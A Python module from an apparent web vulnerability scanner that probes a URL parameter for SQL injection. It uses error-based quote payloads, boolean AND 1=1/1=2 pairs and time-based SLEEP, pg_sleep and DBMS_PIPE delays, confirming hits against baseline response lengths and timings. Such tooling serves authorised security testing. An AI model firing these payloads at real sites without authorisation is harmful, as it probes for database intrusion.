"""Error / boolean / time based SQL injection detection with baseline confirmation."""
import re, time
from urllib.parse import urlsplit, parse_qs, urlencode

import requests

UA = {"User-Agent": "Mozilla/5.0 (compatible; xsslab)"}

ERR = re.compile(r"(SQL syntax|mysql_fetch|ORA-\d{4,}|PostgreSQL.*ERROR|SQLite.*error|"
                 r"unclosed quotation|Microsoft OLE DB|ODBC SQL Server|"
                 r"System\.Data\.SqlClient|Warning.*mysql_|syntax error at or near)", re.I)

ERRORS = ["'", "''", '"', "')", "';", "\\", "%27", "')-- -"]
BOOLEAN = [("' AND '1'='1", "' AND '1'='2"), ("1 AND 1=1", "1 AND 1=2"),
           ("' AND 1=1-- -", "' AND 1=2-- -")]
TIME = [("' AND SLEEP(4)-- -", 4), ("';SELECT pg_sleep(4)-- -", 4),
        ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',4)-- -", 4),
        ("' AND 1=(SELECT 1 FROM pg_sleep(4))-- -", 4)]


def _u(url, param, val):
    p = urlsplit(url)
    q = parse_qs(p.query, keep_blank_values=True)
    q[param] = [val]
    return p._replace(query=urlencode(q, doseq=True)).geturl()


def _get(url, gate):
    if gate:
        gate()
    try:
        return requests.get(url, timeout=18, verify=False, headers=UA, allow_redirects=True)
    except Exception:
        return None


def _baseline(url, gate, n=3):
    times = []
    for _ in range(n):
        t0 = time.time()
        r = _get(url, gate)
        if r is not None:
            times.append(time.time() - t0)
    return max(times) if times else 0.0


def test(url, param, gate=None):
    base = _get(url, gate)
    if base is None or "html" not in base.headers.get("content-type", ""):
        return None
    blen = len(base.text)

    for p in ERRORS:
        r = _get(_u(url, param, p), gate)
        if r is None:
            continue
        m = ERR.search(r.text)
        if m:
            return {"technique": "error", "payload": p, "ctx": "sql",
                    "evidence": m.group(0)[:160]}

    for t, f in BOOLEAN:
        rt = _get(_u(url, param, t), gate)
        rf = _get(_u(url, param, f), gate)
        if rt is None or rf is None:
            continue
        if rt.status_code != 200 or rf.status_code != 200:
            continue
        diff = abs(len(rt.text) - len(rf.text))
        if diff <= max(80, blen * 0.03):
            continue
        if abs(len(rt.text) - blen) >= abs(len(rf.text) - blen):
            continue
        rt2 = _get(_u(url, param, t), gate)
        rf2 = _get(_u(url, param, f), gate)
        if rt2 is None or rf2 is None:
            continue
        if abs(len(rt2.text) - len(rf2.text)) <= max(60, blen * 0.02):
            continue
        return {"technique": "boolean", "payload": t, "ctx": "sql",
                "evidence": f"len {len(rt.text)}/{len(rf.text)} vs base {blen} (confirmed)"}

    base_t = _baseline(url, gate)
    for p, secs in TIME:
        t0 = time.time()
        r = _get(_u(url, param, p), gate)
        if r is None:
            continue
        dt = time.time() - t0
        if dt < max(secs, base_t + 2.5):
            continue
        t1 = time.time()
        r2 = _get(_u(url, param, p), gate)
        if r2 is None:
            continue
        dt2 = time.time() - t1
        if dt2 < max(secs, base_t + 2.0):
            continue
        return {"technique": "time", "payload": p, "ctx": "sql",
                "evidence": f"{dt:.2f}s and {dt2:.2f}s vs baseline {base_t:.2f}s"}
    return None